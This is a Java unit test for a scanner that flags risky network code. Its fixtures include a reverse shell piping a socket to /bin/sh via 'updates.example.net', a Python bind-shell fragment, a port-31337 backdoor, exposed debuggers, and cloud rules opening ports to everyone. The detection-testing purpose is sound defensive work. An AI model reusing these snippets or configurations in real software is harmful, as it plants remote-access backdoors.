package com.codeagent.core.network;

import com.codeagent.core.CodeGraphEngine;
import com.codeagent.core.model.CodeNodeKind;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;

import static org.assertj.core.api.Assertions.assertThat;

class NetworkScannerTest {

    @TempDir
    static Path root;

    @BeforeAll
    static void write() throws IOException {
        write("src/ops.js", """
                const net = require('net');
                const inspector = require('inspector');
                // net.createServer() 는 주석이라 보지 않는다
                const admin = net.createServer((socket) => socket.pipe(socket));
                admin.listen(4444, '0.0.0.0');
                if (process.env.DEBUG_REMOTE) inspector.open(9229, '0.0.0.0');
                """);
        write("src/app.js", """
                const express = require('express');
                const http = require('http');
                const app = express();
                http.createServer(app).listen(3000);
                """);
        write("src/update.js", """
                const net = require('net');
                const { spawn } = require('child_process');
                const client = new net.Socket();
                client.connect(8443, 'updates.example.net', () => {
                  const sh = spawn('/bin/sh', []);
                  client.pipe(sh.stdin);
                });
                """);
        write("tools/agent.py", """
                import socket, subprocess, os
                s = socket.socket()
                s.bind(("0.0.0.0", 7000))
                os.dup2(s.fileno(), 0)
                """);
        write("cmd/main.go", """
                package main

                import (
                    "net"
                    _ "net/http/pprof"
                )

                func main() { l, _ := net.Listen("tcp", ":9000"); _ = l }
                """);
        write("Backdoor.java", """
                class Backdoor { void run() throws Exception { new java.net.ServerSocket(31337); } }
                """);
        write("package.json", """
                { "scripts": { "start": "node --inspect=0.0.0.0:9229 server.js" } }
                """);
        write("Dockerfile", """
                FROM node:20
                EXPOSE 3000 9229
                CMD ["node", "--inspect=0.0.0.0:9229", "src/server.js"]
                """);
        write("docker-compose.yml", """
                services:
                  web:
                    build: .
                    ports:
                      - "3000:3000"
                  cache:
                    image: redis:7
                    ports:
                      - "6379:6379"
                  db:
                    image: postgres:16
                    ports:
                      - "127.0.0.1:5432:5432"
                  mongo:
                    image: mongo:7
                    ports:
                      - target: 27017
                        published: 27017
                """);
        write("infra/network.tf", """
                resource "aws_security_group" "app" {
                  ingress {
                    from_port   = 443
                    to_port     = 443
                    protocol    = "tcp"
                    cidr_blocks = ["0.0.0.0/0"]
                  }
                  ingress {
                    from_port   = 22
                    to_port     = 22
                    protocol    = "tcp"
                    cidr_blocks = ["0.0.0.0/0"]
                  }
                  ingress {
                    from_port   = 5432
                    to_port     = 5432
                    protocol    = "tcp"
                    cidr_blocks = ["10.0.0.0/8"]
                  }
                }

                resource "aws_security_group_rule" "everything" {
                  type        = "ingress"
                  from_port   = 0
                  to_port     = 65535
                  protocol    = "-1"
                  cidr_blocks = ["0.0.0.0/0"]
                  security_group_id = aws_security_group.app.id
                }

                resource "google_compute_firewall" "admin" {
                  name    = "admin"
                  network = "default"
                  allow {
                    protocol = "tcp"
                    ports    = ["6379"]
                  }
                  source_ranges = ["0.0.0.0/0"]
                }
                """);
        write("test/net.test.js", """
                const net = require('net'); net.createServer();
                """);
    }

    @Test
    void 웹_프레임워크_밖에서_여는_포트와_원격_디버거를_찾는다() {
        assertThat(sinks()).contains(
                "src/ops.js:4 LISTENER net.createServer",
                "src/ops.js:6 LISTENER inspector.open",
                "tools/agent.py:3 LISTENER socket.bind",
                "cmd/main.go:5 LISTENER net/http/pprof",
                "cmd/main.go:8 LISTENER net.Listen",
                "Backdoor.java:1 LISTENER ServerSocket",
                "package.json:1 LISTENER --inspect");
    }

    @Test
    void 밖으로_잇는_소켓에_셸을_붙이면_뒷문_후보다() {
        assertThat(sinks()).contains("src/update.js:5 BACKDOOR socket + shell", "tools/agent.py:4 BACKDOOR os.dup2");
    }

    @Test
    void 배포_설정에서_밖에_연_위험한_포트를_찾는다() {
        assertThat(sinks()).contains(
                "Dockerfile:2 EXPOSED_PORT EXPOSE 9229 (Node inspector)",
                "Dockerfile:3 LISTENER --inspect",
                "docker-compose.yml:9 EXPOSED_PORT compose ports 6379 (Redis)",
                "docker-compose.yml:17 EXPOSED_PORT compose ports 27017 (MongoDB)",
                "infra/network.tf:12 EXPOSED_PORT 0.0.0.0/0 → 22 (SSH)",
                "infra/network.tf:27 EXPOSED_PORT 0.0.0.0/0 → all ports",
                "infra/network.tf:38 EXPOSED_PORT 0.0.0.0/0 → 6379 (Redis)");
        // 웹 포트, localhost 에만 묶은 포트, 내부 대역에만 연 규칙은 보지 않는다
        assertThat(sinks()).filteredOn(s -> s.contains("EXPOSED_PORT")).hasSize(6);
    }

    @Test
    void HTTP_서버와_주석_테스트_파일은_보지_않는다() {
        assertThat(sinks()).noneMatch(s -> s.startsWith("src/app.js") || s.startsWith("test/") || s.startsWith("src/ops.js:3"));
    }

    private static List<String> sinks() {
        return CodeGraphEngine.analyze(root).draft().nodes().stream()
                .filter(n -> n.kind() == CodeNodeKind.SINK && Boolean.TRUE.equals(n.props().get("network")))
                .map(n -> n.filePath() + ":" + n.startLine() + " " + n.props().get("category") + " " + n.props().get("api"))
                .toList();
    }

    private static void write(String path, String text) throws IOException {
        Path file = root.resolve(path);
        Files.createDirectories(file.getParent());
        Files.writeString(file, text);
    }
}
